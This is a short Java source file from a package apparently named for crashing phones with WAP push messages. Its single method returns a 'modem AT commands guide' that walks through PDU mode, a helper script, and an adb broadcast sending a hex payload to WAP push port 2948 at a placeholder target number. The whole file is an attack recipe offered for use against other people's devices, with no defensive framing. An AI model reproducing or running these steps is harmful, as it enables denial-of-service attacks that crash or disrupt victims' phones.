package com.markb.wappushcrash;

public class ModemGuide {
    public static String getGuide() {
        return "MODEM AT COMMANDS GUIDE\n" +
                "------------------------\n" +
                "1. Connect a compatible 4G/LTE USB dongle to your PC.\n" +
                "2. Ensure the modem is in PDU mode: AT+CMGF=0\n" +
                "3. Use the Python script 'sms_deliver.py' with the --port flag.\n" +
                "4. Or use ADB to run the following:\n\n" +
                "adb shell am broadcast -a android.provider.Telephony.SMS_DELIVER " +
                "--es address \"YOUR_TARGET_NUMBER\" --ei port 2948 " +
                "--es data \"01068880808000BE\"\n\n" +
                "Note: ADB broadcast requires a debuggable build or root.";
    }
}
